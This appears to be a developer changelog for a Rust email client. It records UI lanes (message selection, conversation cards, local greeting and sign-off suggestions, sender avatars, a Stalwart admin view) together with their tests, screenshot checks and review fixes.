- Checks: cargo test 1731 + 1 passed; release build 0 warnings; privacy-check clean. Mockshot --all after: 95/98 as before (baseline e5085be: 96/98 with the same two failures): `mail-shortcuts` (S2.card-w fails on the mock: bad probe, not this lane) and `shell-dialog-confirm` (B3, no step opens the dialog), both failing before too; `compose-identities` dark failed twice in the full run under load (the From menu not yet drawn at the screenshot) and passed 4/4 alone after, and 2/2 with the baseline exe: flaky, not the toolkit. Every settings, shell, mail, compose, calendar, contacts and files screen passes, light and dark. Before/after crops: `../review/img/v29-pin/` (toast-light/dark, palette-dark, settings-page-light, dropdown-light/dark, focused-field-light/dark (focus G: inner glow, no bottom bar), infobar-light/dark (Info tone, InfoBar F), send-split-light/dark).

### v29-pin, round 2: toolkit 6b3433c (K-ib, side actions)

- Merged origin/main 3f07527 (v29-list): only PLAN.md and CHANGELOG.md conflicted (both lanes' entries kept); the code merged on its own.
- Pin 078d097 -> 6b3433c490844eabeeb8d69fab62171979bef2ca (main: #179 K-ib, `InfoBar::side_actions` / `actions_beside`). No API break.
- The reader's spam and remote-images bars (`reader_pane`, keys `spam` / `images`) ask for `side_actions(true)` on top of `inline_actions`: the buttons sit at the right beside the wrapped message, as the mock's `.ib-actions`; where that would make the bar taller or squeeze the text (a narrow reader, the images bar at 1280) the toolkit puts them on the bottom row as before. Hits and hover come from `InfoBar::parts`, so nothing relied on the bottom row. The read-receipt and list bars and the invitation card are unchanged.
- Automation: `shell` has `reader_banners` (each banner's key, its buttons' and close button's screen rects) so the buttons can be clicked by script.
- Checks: cargo test 1739 + 1 passed; release build 0 warnings; privacy-check clean. Mockshot, the 32 mail probe files (light and dark): 32/32 pass, as on main 3f07527 (no new failures). Banners in the app (demo `mockups-banners`, background window) at 1800, 1280 and 1060 px windows, light and dark, before/after strips in review/img/v29-pin/banners-*-compare.png: wide, both bars have the buttons beside the text; at 1280 the spam bar keeps them on its title row and the images bar falls back to the bottom row; at 1060 both fall back. Clicked by automation at 1800 and 1060: Move to Junk (marked as spam, the message leaves the Inbox), Show images and Always from this sender (the bar goes; the demo says trust is not remembered), and both close buttons.

## v29-list: Bulwark selection, right-click that opens nothing, calmer loading (v29-list, 2026-12-02)

Owner's report on the real account (briefs/owner-v29 10-14).
- Right-click (`list::MessageList::context_press`, `ctx`): a row outside the selection is targeted alone (outlined in a 60% accent ring on the hover fill), the selection and the reader stay; a row of the selection targets the selection. `reading::targets(true)` answers the target while its menu is up; `Shell::after` drops it when the menu goes (flyouts opened from it keep it). `menu_event`: a right press outside the open menu closes it and goes on to what is under it, so another row's, folder's, tag's or contact's menu opens there at once (blocked before); a menu that jumps place cross-fades (`motion`, `last_menu`). Contacts: the row's menu is built for its id (`contact_menu`), the details stay, the row is outlined (`Page::set_ctx`). Calendar: a right click no longer selects the event or opens its details (`ctx_for`, drawn as the selection frame while the menu is up; Open still goes to the day with details). Files keep select-on-right-click (no reader there).
- Selection as Bulwark (`list.rs`): check mode (`checking`; `checks()` = check mode with something checked, or several selected). A click on an avatar (`on_avatar`, 4 px around it) enters it with that row alone checked (Bulwark: the open row is not added) and then adds rows; a checked avatar unchecks on release (a drag can still start there); Ctrl/Shift clicks as before; `x` (single-key setting) and Space in the list check the cursor row (`toggle_check`; before, `x` resolved to `ToggleSelect` and nothing handled it); in check mode the arrows move the cursor only (`key_cursor`); a plain click on a row opens it and leaves check mode; Escape and Clear leave it (`Shell::leave_checks`). One checked row keeps the reader as it is; several show the summary as before, and the message it showed is remembered (`checks_return`) and opened again when check mode ends, so Escape goes back to it.
- Drawing: no ticks and no indent any more. The avatar cross-fades into the kit's `.av.check` in its own box (sender colour to accent, letters out, white check in, a 14% dip in size half way: `draw_avatar_check`), checked rows fade to the soft tint (`--on`, the selection bar's colour, no accent bar), the open row keeps its fill and bar outside check mode. Hovering an avatar shows the check it would get (outlined). One-line densities (no avatar) show a small accent check in the unread-dot slot. The list head swaps to the selection bar at the head's height (`selection_bar()` = `checks()`, so 1 checked has "1 selected") and cross-fades in place (`fx.head`, 120 ms). Per-row progress is on the animator (`motion_checks`, `row-check` per message id, 160 ms ease-out; reduced motion: instant).
- Loading: new mail above a list sitting at its top slides in (`MessageList::rebuild` keeps the old rows in place for the frame and records `slide`; `motion_slide` animates the scroll to 0 in 220 ms; a wheel takes over; scrolled down, the rows stay where they are and nothing moves, as before). Before, the anchored rebuild hid the new rows above the view at the top too. Another folder or search fades its head with its rows (`Keys::head_of`), so the new name never sits over the old rows. The message page (`mailview` shell): `ready` waits for the page's images to have their sizes (loaded, failed or blocked; at most 350 ms after it is laid out), so it does not reflow once shown, and `reveal(seq, fade)` fades the new frame in over the old one in 120 ms (old removed after), no blank between messages; reduced motion swaps at once.
- Automation: `arrive [N]` (demo: N new messages at the top of the list, as a push's sync brings them).
- Tests: `list::tests` (avatar check in place, one-line rows without a target, x/Space and arrows in check mode, right-click target and retarget, the target through a rebuild, new mail slides in at the top only), `motion::tests::a_slide_runs_to_the_top_and_gives_way_to_the_wheel`, `calendar_page::tests::a_right_click_targets_the_event_and_opens_nothing`.
- Probes: mail-multiselect(-dark) pass against the updated mock (`docs/mockups/mail-multiselect.html`: checked rows show `.av.check` and the `--on` tint, unchecked rows their avatars, no ticks); mail-shortcuts' `S2.card-w` moved to y 158 (the sheet has an `x / Space  Select (check) email` row now, and the probe already failed on the mock at 120); all 32 mail probe files pass light and dark, the window never came to the front.
- Evidence (review/img/v29-list/): before/after strips of selection enter/exit (light, dark), right-click retarget, folder open, message open, new mail at the top and scrolled; before = the owner's try3 build (new mail: this branch with the slide switched off, the demo had no `arrive` before).
- Opus review fixes: (1) a second arrival during a slide slides too: `MessageList::sliding` (set by `motion_slide`, cleared when the slide ends or the wheel moves the list) makes a rebuild count as at the top, the new rows are found ahead of the old first row, `slide` is the anchored scroll and `motion_slide` restarts the tween from there (before, the second rebuild moved the scroll, the slide read that as the wheel and stopped with the new mail above the view); test `new_mail_above_a_list_at_its_top_slides_in` (two quick arrivals), demo strip `after-new-mail-two-quick` (`arrive 1` twice). (2) The mail menu's Reply/Reply all/Forward and Tag act on the ids the menu was opened for (`mail_cmd`: `compose_for`, `tag_menu_ids`), never on the selection; ids that left the list while the menu was up are dropped and with none left the command does nothing (`still_here`, test `menu_target_tests`). (3) The page shell: each reveal removes only the frame it faded over (`mine`), so a quicker next reveal keeps its own frame under its fade (no flash on fast switching); test `each_reveal_removes_only_the_frame_it_faded_over`.
- Live check (local Stalwart as alice, throwaway profile under a scratch APPDATA, settings sync off, Remember me off; 14 messages imported with Email/import, two of them HTML with an inline image without width/height, four arrivals imported while the app ran; nothing sent): 16/16 pass: new mail at the top slides in (scroll 0, first row, reader kept), two arrivals 120 ms apart both show at the top, scrolled down the same row stays on top (scroll 400 -> 478), the HTML message shows with its picture and the text under it already in place (no reflow in the strip), fast switching between two HTML messages ends revealed, right-click opens nothing and retargets with the menu open, avatar clicks check in place with the reader unchanged and Escape goes back; all imported messages destroyed, folder counts identical before and after, the window never came to the front. Strips: review/img/v29-list/live-*.png.
- Not verified: real mouse right-clicks (automation `rclick`). Known: Files still select on right-click.

## v29-consist: confirmations, formatting and consistency (2026-12-02)

Design review §4 and fix-list 7–8, with the Settings, Mail search and Contacts follow-ups.
Baseline: `3f07527` (v29-list). The toolkit pin that later advanced on `origin/main` is a separate lane.

- 4.1–4.2: ordinary confirmations share the dimmed card and a bottom-right footer, with Cancel
  before the named action. Mail uses the existing confirmation preferences and Undo for reversible
  actions; Files Trash asks and supports Restore. Permanent Mail and Files deletion still needs a
  second Delete; Enter on a Send warning returns to editing. Side panels save on change. Contacts,
  the Files attachment picker and Settings text editors use explicit Save or Attach. The picker
  disables Attach until a file is selected. Sieve Save validates and activates the script; a failed
  save keeps the text available for correction. The composer's Send stays in place.
- 4.3–4.6: Mail, Files, Contacts and Calendar display dates through `cal_fmt` with General's region
  and time preferences and en dashes for ranges. Avatars share the rounded-square shape, initials
  rule and display-name colour. Use British spelling, Spam / Report spam / Not spam, Star / Unstar /
  Starred, and Search filters in Mail versus Rules in Settings. Ctrl+Shift+F opens Search filters
  even with a message selected; Ctrl+F retains its context and Ctrl+N opens a new Calendar event.
- 4.7–4.9: Mail's in-place checks were already present; Files keeps its checkbox column and
  Contacts its single selection. The command palette dims the window like the shortcuts sheet.
  Mail and Files use the same quota units. The whole-view motion redesign is deferred.
- Settings shows a no-match state and inline empty states for Rules, Script and Recovery; Settings
  and Contacts have one search field each. Mail's no-results state offers Include Spam and Trash
  and Clear filters with an empty reader. Contacts detail labels fit longer phone types, and the
  editor presents partial birthdays as dates.
- Already at baseline: Mail Undo, tooltips and shortcuts-sheet layout, parked drafts, toast
  placement, consolidated Settings, Calendar Tasks, RSVP and overlap, and Mail check-in-place.
- Evidence: `../review/img/v29-consist/{before,after}/report.md`; 52 light/dark scenes, from 34/52
  (273/297 probes) at baseline to 52/52 (297/297). `compare/` holds paired screenshots; `behaviour/`
  under each side captures the keyboard and confirmation checks. Both apps stayed in the
  background on isolated demo profiles. Live server writes were not verified.
- Toolkit request: an inline, read-only empty-state row in `Form` so Settings can use it directly.

### Review follow-up

- Ctrl+Shift+G forwards with single-key shortcuts off, including when the HTML reader has focus.
- Shared confirmations show the focused button; Tab, Shift+Tab and arrows move focus,
  Enter or Space activates it and Escape cancels. Only reversible mail and file actions default
  to the action. Recovered drafts and Empty Trash/Spam default to Cancel. Settings resets
  and the simple delete rows use the same dialog; identity and security changes keep their
  existing account and permission checks and their own confirmation.
- A stale mail selection asks the user to review it; permanent mail deletion ignores double-clicks
  and any second press within 300 ms. A Sieve save whose session changed unlocks only that editor
  and retains the script. Widening a folder search adds Spam and Trash beside the open folder.
- Merged `origin/main` at `d5bc9c0` with the toolkit pin, caret, admin and smart composer work,
  and the owner-approved privacy checker support for the co-author trailer.
- Merged `origin/main` at `85282f0`: shared confirmations now keep a card's own mailbox context,
  and the repeat-key guard applies to both the reader page and expanded conversation cards.

## v29-thread: conversations as cards in place, reply-all past a forward (v29-thread, 2026-12-02)

Owner: the old view swapped the clicked message into the expanded slot at the bottom (the newest moved up as a row). Now as Gmail/Outlook/Apple Mail/Bulwark.
- Model `ui/thread_view.rs` (pure, tested): `Conv` keeps the cards in `receivedAt` order and never reorders; `open` per card (several at once), `folded` per card. On open: newest non-draft + the list's message + unread expanded; `fold` folds every run of >= 3 collapsed cards after the first message except the run's last (owner's five: first, "2 more", one, newest). Collapsing never folds again (nothing above moves); a divider unfolds its run in place; Expand all / Collapse all clear folding. Keyboard: `step` walks lines (a divider is a stop), `activate` toggles / unfolds / opens a draft. Scroll math: `anchored`, `open_offset`, `reveal`, `between`.
- Pane (`reader_pane.rs`): the conversation is laid out from `Conv::entries`; the list's message (`Conv::main`) keeps the reader's own body (banners, attachments, main page), every other expanded card has a `CardBody` (header, text with its own selection and quote pill, attachments, or a page slot `CardSlot`). Heights animate with `card_frac`/`row_frac` (content cut at the card edge, no cross-fade); the clicked card is anchored (`anchor`: index + px under the view top) so its header stays put while it and bodies above change; the first layout scrolls to the first unread (else the list's) card only when its header and 120 px would not show. `Part::Thread(i)` toggles, `ThreadMore(i)`, `CardReply(i)`, `CardMore(i)`, `CardQuote`, `CardAtt`, `CardImages`.
- Window (`window/thread_web.rs`, new): `conv_open` from the thread list; card bodies through `msgload::fetch_for_open` (cache first) or the demo (`demo_mock::thread_body`); mark read on expand by Settings > Reading delay (0 at once, N ms if still expanded, -1 never); a pool of up to 6 card pages (`MailWeb::create_card`, events tagged, own `WebEvent::Height`), pages made by `main.rs page_for` (sanitised, remote content by policy/sender, links off for phishing); stills under popups and for screenshots per card page; motion keys `("thread-card", id)` / `("thread-row", id)` on `fluent::MOVE`, reduced motion jumps; idle CPU 0.0 measured (10 s, demo, a page card open).
- Pages in a conversation are as tall as themselves: the shell's `conv(on)` hides the frame's vertical scrollbar and forwards the vertical wheel (`wheel:dy` -> `WebEvent::Wheel`), `at(y)` scrolls the page to the part the clipped slot shows (`Reader::page_top`, `CardSlot::top`); view resizes do not re-measure in that mode. Pages paint the card fill (`mailview::set_conv_bg`, `dark_mail::css_on`), so no darker box inside the card. Fixed on the way: card views no longer touch the reader page's height bookkeeping (`shown()` only for tag 0).
- Keys in the reader: n / j next, p / k previous, Enter / o toggle, ; expand all, : collapse all (sheet section "Conversation", palette `mail:expand-all` / `mail:collapse-all`, toolbar ⋯ and card ⋯). Card ⋯: Reply, Reply all, Forward, read/unread, star, Move, Archive, Delete, Expand/Collapse all; the main card's ⋯ keeps the full context menu. The reply bar answers the newest message (Reply all), a card's Reply answers that card (fetched first if needed). Drafts are draft cards (red "Draft"), a click opens the composer.
- Reply all: `compose::reply_all_recipients` (one function for the composer and the reply bar's names) leaves out the login, identities, Delivered-To family and now `X-Forwarded-For` / `X-Forwarded-To` addresses (Gmail forwarding); no address hard-coded. Tests in `compose.rs`.
- Mockups: `mail-thread.html` description updated; new `mail-thread-expanded.html` (middle card expanded in place) with probes dark+light (`T.page-on-card`, `T.card-top`), `mail-thread-light.toml`. All mail probes pass light and dark (the mail-shortcuts S2.card-w mock-side failure is pre-existing).
- Evidence: `review/img/v29-thread/` (1-open .. 7-collapse-all light+dark; strips open, expand, collapse, more).
- Not done / not verified: text selection across two cards; a card's attachments only save (no preview/thumbnails); theme change re-shows open card pages; no live Stalwart run (unit tests cover the forwarded headers).

### v29-thread review fixes (on v29-tmerge, 2026-12-02)

Opus review of b6a6e29 and the owner's bug (a sent reply did not show in the open conversation), one commit per group:
- #1 card Delete/Spam/Archive/marks from a card's menu act from `mail::CONV`: each message from its own mailboxes (`set_conv_messages`), never the folder the conversation was opened in (a Trash-opened thread no longer destroys its Inbox cards). Test `role_tests::a_card_acts_from_its_own_mailbox_not_the_folder_shown`.
- #2 #9 card pages blanked and freed on `conv_open` (reopened thread: no 120 px card), with no conversation, and before "Show images" frees one; hidden while the reader is off screen.
- #3 #4 `reply_all_recipients`: an own message is answered to its To/Cc (Reply too), all addresses filtered through the user's own; the reply box skips Trash/Junk-only messages (`Card::away`). Forwards count only when the topmost X-Forwarded-To (else last X-Forwarded-For address) is the login, an identity or the topmost Delivered-To; only topmost headers are read. Tests incl. forged forwards.
- #5 a draft the list opened expands in its conversation. #6 #7 n/p walk cards, j/k are next/previous email; while the ring is on a card the action keys and toolbar act on it.
- #8 + owner bug: `conv_refresh` after send / undo send / every sync delta (one fetch at a time, thread cache refreshed), `Conv::merge` (cards keep place and state; new ones grow in expanded; gone ones leave, never the list's message), new card brought into view by a scroll glide (`tv::bring_in`, `scroll_goal`); card Delete/Spam takes the card out at once and retargets the reply box. Demo: replies join their thread (`DemoOut::thread`).
- #10 per-card link state (`MailWeb::set_links_off`, `follow_link_with`). #11 conversation pages leave wheel and scroll keys to inner scrolling areas (`inner()`), the rest scroll the reader (keys reach it via `page_key`).
- #12 card bodies queue (3 at once), delayed marks on one timer (`Timer::ConvMark`), off-screen lines not drawn. Menu fades skip card pages (`over_card_page`).
- Cold start: the reader's page revealed in 180-320 ms from a fresh process, a card's in 560-730 ms (WebView2 creation per card); one spare card page is kept ready while a conversation shows: 42-45 ms.

## v29-smart: greeting and sign-off suggestions (v29-smart, 2026-12-02)

Owner request: "Gmail-like but better smart completion for 'Hi [name]' and then 'Kind regards', 'Best' etc. with my name below it." Local and deterministic: no service, nothing leaves the machine.

- Logic in `src/smart_compose.rs` (pure, `suggest(Input, Style) -> Ghost`); the composer keeps `ghost` (`ui/composer.rs`: `ghost_refresh`, `ghost_shown`, `ghost_take`, drawn after the caret in the placeholder ink `--muted`, same face and size as the body). compose.rs only gained `signature_text(i)`; `rte/quote.rs` gained `QuoteView::start`; `bodycache::each`, `listcache::each_row` read the caches.
- Greeting: first non-empty line, before any quote. Hi, Hello, Hey, Dear, Good morning/afternoon/evening (the one for the hour first), Merhaba, Selam, Sayın; case-insensitive with the Turkish i's folded ("SAYIN", "sayin"). The word is completed from 2 letters (the top-ranked one from 1: "H" -> "i Anna,"), then the names: one "Hi Anna,", two "Hi Anna and Ben," ("ve" in Turkish), three or more, a contact group or a list address (team@, dev-list@, all-staff@, *-l@) "Hi all," ("herkese", formal "Sayın Yetkili,"). Names: the address book's name for the address first, then the display name ("Last, First", titles, suffixes, "(ACME)" / "| ACME" notes, all-caps and all-lower names title-cased, Turkish İ/I kept), then the address only when it clearly holds a first name (`anna.smith@`, or `anna@` from a built-in list of common first names; not `asmith@`, `j.smith@`, `info@`); else nothing after "Hi ". Role names ("Support desk", "The Example Digest") give no name. Replies: To only, not Cc. "Dear" mirrors a formal original (first line "Dear Mr/Dr X", "Dear First Last", "Sayın X Bey"): "Dear Dr. Ito," or "Dear Anna Smith,"; "Sayın" always takes the full name.
- Sign-off: a later line, above the quote and above a "-- " signature. Kind regards, Best regards, Best, Best wishes, Regards, Warm regards, Thanks, Thank you, Many thanks, Cheers, Sincerely, Yours sincerely, Saygılarımla, Teşekkürler, Teşekkür ederim, İyi çalışmalar, İyi günler, Sevgiler, Selamlar, each from enough letters that sentence starts ("Th", "The", "Che", "Be") offer nothing; "Ki" -> "nd regards," then the sender's name on the next line. Name = the From identity's display name (or the override's; a note in brackets dropped: "Robin (work)" -> "Robin"), made again when From changes. No name line when the identity's signature holds the name and that signature is below in the message (turned off: the name is added), or the next line already is the name. First name only when the user's sent mail signs so more often than with the full name. When the line under the caret has text, the name is drawn after a return mark on the same line (it would cover that text).
- Style: counts of greetings, closings and first-name/full-name sign-offs. Learned from each message sent here (`learn_sent`, kept in `compose-style.json` in the profile: counts only, halved past 400 so recent style wins) and, per session in memory only, from the user's own mail already in the body cache (full text) and list cache (previews: greeting only), read when a composer opens (`scan_caches`, nothing fetched, each message once, forgotten at sign-out). Ranks the candidates; defaults Hi / Kind regards.
- Keys (`smart_compose::key_act`, used by `composer_field_key`): Tab or Right takes the suggestion shown (one undo step, caret after it); Escape drops it; Shift+Tab / Shift+Right and every other key pass; with no suggestion shown Tab moves the focus as before. Only at the end of a line, never with a selection, an input method composing or the @ list open; any edit or caret move makes it stale (it goes). Works the same in new mail, replies and forwards (the composer is one plain text area, plain-text mode included).
- Setting: Settings > Composing > Writing "Suggest greetings and sign-offs" (`smartGreetingsEnabled`, on).
- Screen readers: the app has no accessibility tree yet (toolkit `a11y` is not used and has no live regions), so "Suggestion: Kind regards, Robin Ashgrove, Tab to accept" (`Ghost::announce`) is only in `composer state` (`suggestion`). Toolkit ask: live-region announcements in `mdshared_ui::a11y`.
- Automation: `composer type body TEXT` types at the caret (`\s` space, `\n` new line) and makes the suggestion; `composer state` has `suggestion: {insert, announce}`.
- Mockup `docs/mockups/compose-suggest.html` (light/dark; `.ghost` in kit.css), probes `compose-suggest(-light).toml`.
- Also fixed: the composer added the body's offset to the text area's caret rectangle, which the toolkit already gives in window coordinates. The @ list opened away from the caret and the input method's window was placed wrong ("the input method's caret still does not follow the body caret", U6b). Both now sit at the caret (review/img/v29-smart/at-list-under-caret.png).
- Checked: `smart_compose` unit tests (names, groups and lists, address book first, formal mirroring, greetings and closings, the signature check, ranking and learning, stale ghosts, `key_act`) and composer tests (Tab takes as one undo step, a caret move, a selection and the setting drop it, the sign-off follows a From change); probes compose-suggest and compose-suggest-light 6/6 against the mock (ghost within 1 px); compose-new, compose-new-light, compose-inline and compose-reply-quote still pass. Live in the background demo (never foreground): "Hi " -> "Ada," -> Tab; "Ki" -> "nd regards," + "Robin Ashgrove" -> Tab; "Bes" -> Best regards, Escape drops it (review/img/v29-smart/frames-dark.png, frames-light.png).
- Not verified: a real keyboard and Narrator (no accessibility tree), the learning from real Sent mail in the caches (unit tested on text only), a real account's identities and signatures, Turkish input with an IME.

### v29-smart review fixes (Opus review of 74af0f8)

1. A ghost carries `context_key` (hash of To, the sender and the whole text) and is stale when any of them changes, also on a same-length edit elsewhere; it goes when the body loses the keyboard.
2. A closing always needs its own number of letters (the table's), however high it ranks: with Thanks, Cheers, Best, Sincerely learned, "Th", "Ch", "Be", "Si" still offer nothing.
3. The cache scan checks the seen set before converting anything, waits for the identities and credits each message to the identity it came from, converts HTML on a worker, and does nothing with the setting off.
4. Text under the quote is the user's own block (`QuoteView::span`, `smart_compose::spot`): the greeting at its start, closings in it; what is learned is the user's text above and below the quote.
5. The signature and next-line checks stop at the end of the user's block (a forwarded message's "-- / name" no longer counts).
7. Names lose bidi controls, zero-width and other invisible characters (controls become spaces) and are capped at 64 characters.
8. The user's own addresses (login, identities, the sender) are not greeted, as reply all leaves them out.
9. The counts are written only once a send has really gone: with no hold at once, with undo send when the hold ends (a newer send counts the older), never for a failed or undone one (`Sent.style`, `learn_style`). The file is read again just before, written to a temporary file and renamed over.
10. A suggestion taken and then undone (Ctrl+Z) is not offered again at that place, so the next Tab moves on.
11. `spot` runs first on every keystroke (caret at a line's end, a word that can start a greeting or closing); the To parse, own addresses, signature and the text after the caret are read only past it.
- Ghost placement: `ghost_cy` centres the ghost's text box where the body's is, from the caret whether it is the whole line, the text box on the baseline (lane v29-caret) or the ascent on the baseline.
- Tests: 28 in `smart_compose` (12 new: learned closings, below the quote, signature stops at the quote, invisible characters, own addresses, the cheap test, ghost placement, the atomic merge-write, the cache scan once per message and per identity, To/sender change, undo after taking).
- Recheck fixes: the closing finds the signature in the user's text after the caret on both sides of the quote, never in it (a reply's signature sits under the quote by default); a Ctrl+Z after the hold ran out but before its tick, quitting, and a session ending during a hold count the send (it still goes out); a cache scan begun before a sign-out merges nothing (`SESSION_GEN`); `Style::merged` halves past 400 like `add`; the signature is taken out of the text learned from (`without_signature`: with the separator off it followed the closing). Tests: 4 more (signature under the quote, signature not learned from, merged decay, ended-session scan).
- Alignment (owner's screenshot on the real account, 100%): the ghost stood 1 device px low and 1 px right of where its text goes when taken (1 px low and right at 125%, 1 px low at 150%): it was drawn with `Painter::text` centred on the caret's middle and started after the caret's width, a different layout and rounding from the body's lines. Now `composer::draw_ghost` lays the caret's paragraph and the suggestion out together in a read-only text area of the body's face, size, line height and width, placed at the paragraph, and draws it clipped to what follows the caret (from the device column of the text's true advance; after a space, one column earlier): the very layout of the accepted line, kerning, sub-pixel positions and wrapping included. `smart_compose::ghost_top` takes the line's top from either caret shape (main's whole-line caret, v29-caret's text-height one). Test `ghost_pixels`: offscreen, the ghost against the accepted text, pixel for pixel at 100, 125, 150, 175 and 200% with both caret shapes, six cases (Turkish letters, a wrapped paragraph, a two-line sign-off); only pixels a typed glyph also inks (a "y" tail under the next glyph) may differ. In the app (demo, 100%, light and dark) the ghost's ink box equals the taken text's. A reply's "•••" pill is not moved by the ghost; with the pill right under the caret's line the name follows after "↵" instead of covering it. Crops: review/img/v29-smart/align-{light,dark}-{100,150}.png, align-app-{light,dark}.png.
- Merged with v29-caret: the body is drawn by `caret::draw_area_lined` (v29-caret's `draw_area`, also giving the caret's line); the ghost is placed by that line, not by the rounded 1.15em caret, so it stays pixel-exact (`ghost_pixels` runs with the v29-caret drawing too). `smart_compose::ghost_cy`/`ghost_top` went.

## v30-senders — sender identity and Privacy & security

- The list and reader draw a contact photo first, then eligible BIMI, Gravatar and company favicon, with the existing initials tile as fallback. Only a validated VMC/CMC adds the verified mark and tooltip. BIMI needs trusted DMARC results for the From domain and the published enforcement policy; list rows read the ordered trace alongside the normal JMAP fields.
- Web pictures and Gravatar are separate opt-ins and also need Remote content to allow the sender (`Always load` or a trusted sender). The reader's one-time Show images grant is for the body. Junk (including messages in Junk seen from search) uses initials unless enabled. Contact photos come from inline cards or the signed-in JMAP server; web requests use domain lookups or a normalized SHA-256 address hash and never use message-body URLs, cookies, or a referrer. Redirects and private DNS addresses are refused.
- Four bounded workers fetch and decode; byte, raster and SVG limits apply before anything is painted. Crash recovery disables web pictures for that run. The profile cache expires photos/favicons after 14 days, BIMI after at most a day or certificate expiry, and definitive misses after a day. Refresh sender icons clears this cache and refetches eligible pictured senders when Mail is shown again; in-flight replies cannot refill a cleared cache.
- The External chip updates in both views and uses the login and all sending identities/aliases through the app's own-domain rules. Show for clean mail too also shows a green clean verdict when spam headers are present; the setting is profile-local and needs no credential-store access to save.
- Checked: `cargo test` (1,794 passed, six ignored; version-resource test passed), release build with zero warnings, privacy check clean. The background mockups demo uses a contact photo, the existing BIMI test certificate and a loopback Gravatar stub. All 34 mail mockshot screens pass (32 existing plus light/dark sender screens); direct demo checks cover blocked content, Junk, both labels, the clean score toggle and refresh in both themes. Captures: `../review/img/v30-senders/final/` and `behaviour/`. Live providers were outside this lane's verification. Windows provides the live TXT lookup; no toolkit change was needed.

### Opus review fixes

- JMAP lists use the old Authentication-Results projection with web sender logos off. Workers reduce ordered headers to an authentication result before handing rows to the UI. If a visible row only has a lightweight DMARC hint and needs a decision, a worker verifies its ordered trace through the signed-in JMAP server. A trusted DMARC failure for the From domain suppresses contact and Gravatar photos.
- Require a VMC/CMC for every BIMI logo. Local gradient references are allowed under the SVG renderer's node, reference and path-work budgets. Larger contact photos use the Contacts decoder and only a 64 px PNG is stored. Startup sweeps expired and obsolete files off-thread; the profile cache is capped at 32 MiB and 2,048 entries. Sign-out removes that login's cache.
- Workers prefer newly visible rows and discard queued work that left the viewport. Avatar preferences reuse the settings/trusted-sender snapshot. Clean mail scores are a small opt-in badge; the C# notes do not establish a Bulwark default, so an unset preference is off. Existing explicit choices are kept.

## v29-admin: the Stalwart admin view back (v29-admin, 2026-12-02)

Owner: "I want the admin page from the Slint UI back." Same scope as the Slint admin (read-mostly; data layer `admin.rs` and `dashboard.rs` unchanged apart from the demo and small helpers).
- Mockup `docs/mockups/admin.html` (20 states picked by `?admin-<state>` or the bar: overview, network, security, the eight management tables with their sub-pages, queue delete asked, action confirm/form/result, both skeletons). Kit pieces only: sidebar rows and expander heads, `.set-card` panels, `.thead`/`.trow`, `.seg`, `.chip`, `.badge.quiet`, the dialog. Charts are drawn from tokens; series colours (brand first, then the dataviz reference blue, aqua, violet, yellow) validated for colour-blind separation, light and dark.
- Where it opens: the rail's Admin (shield) after Files, as the Slint app had it, shown only with an admin API key kept for this server and account (`admin::key`, read at session start and when Settings closes; removing the key hides it). Also palette "Go to Stalwart admin". In the demo: `MDMAIL_DEMO_ADMIN=1` or the automation's `admin open`.
- Its own sidebar: "Server" and the host, Dashboard (11 metric pages; "Task manager" is the WebUI's Tasks metrics, named apart from the Tasks list) and Management (Accounts, Domains, Delivery queue with its count, DMARC reports, Logs, Tasks: Scheduled/Failed/Index queue, Cluster: Nodes/Roles, Actions). Keys: Up/Down/Enter in the sidebar, rows Up/Down/Home/End, F5 refresh, Delete, Enter (Run on Actions).
- Dashboard (`ui/admin_page.rs`): stat cards (value, change chip in the success/error severity, sparkline, info tooltip), area/line/bar charts drawn from the data layer's SVG paths (`scaled` maps the 1000x100 view box into the plot) with legend, y grid and x ticks, crosshair + series dots + tooltip card on hover, ranked bars (22 px rows) with a share tooltip, ratio cards with a meter; range menu (Last hour / 24 hours / 7 days / 30 days) and Refresh. Rows of weighted columns as the data layer gives them; a lone panel fills its row; columns rounded so the last ends at the padding.
- Tables: toolkit `table` head, 28/30 rows, first column semibold, status chips (Active/Running success, Stale/Retry/warn warning, Failed/Inactive/error error), auto columns when the server's fields are unknown, empty and error texts, note/error in the head.
- Writes (only the Slint version's): queue delete now asked twice ("Delete the message to X for good? Press Delete again to confirm.", the trash button armed in the error colours; any other key or press disarms) — the Slint version deleted on the first click; Actions always ask first (confirm dialog, or the action's form for DMARC troubleshooting and Classify a message: fields, TLS tick, the raw message in a toolkit text area), then Running, then the result lines or the error.
- Motion and loading: the view fade on the rail, page and sub-page changes (`motion` key `admin_page`), the page skeleton after 150 ms shaped like what loads (the tab's own cards at their places with bars and plot boxes; table rows with a bar per cell).
- Demo fixture: `ui/demo_admin.rs` (the mockup's rows; the queue keeps deletes for the session) and `dashboard::demo_tab` (made-up samples through the real layout). The demo reaches no server.
- Automation: `admin open [PAGE [SUB]]|go|range N|select N|delete|run ACTION|ok|cancel|type TEXT|tab|tls|message TEXT|hover X Y|skeleton|refresh|state|off`.
- Probes: `docs/mockups/probes/admin*.toml` (10 screens, light and dark: rail mark, sidebar row, head 52, card edges and gaps, chart split, third row, thead line, selected row 28, row pitch 30, armed delete, toast, sub-page switch, chips, dialog footer/top, skeleton). All pass on mock and app.
- Not verified live: the lane rules give no admin API key for the local Stalwart and the key lives in Credential Manager; the live path is the Slint-era data layer (`fetch_section`, `load_tab`, `delete_queued`, `execute_action`) with the window glue off the UI thread, dropped when the session changes or a newer load starts.
- Known gaps vs Slint: none in scope. Differences: queue delete is asked twice (owner's rule); Overview tiles stay unused (they were dead in Slint too); title case in dashboard card titles became sentence case.
- Review fixes (Opus): a held Enter/Space/Delete (key repeat) and the 2nd/3rd press of a double or triple click never answer (trash, Run, the dialog's buttons and tick); a second Delete within 300 ms of the first is the same gesture and the ask lapses after 4 s (`DELETE_SEPARATE`/`DELETE_ARM`, as the composer's discard); the rail follows the admin key as soon as the row is saved (`Act::Applied("admin.key")`) and `open_admin` checks again after leaving Settings; the gate reads `admin::key_for(client)` like the requests; a delete landing after Admin was left still reloads the queue; server text in cells, result lines and errors goes through `admin::clean_cell` (control characters to spaces, bidi/format characters dropped, cut to 200); the page lends its rows to the frame instead of copying them. `writeq::accounts_run_side_by_side` no longer asserts the order the two done callbacks land in.
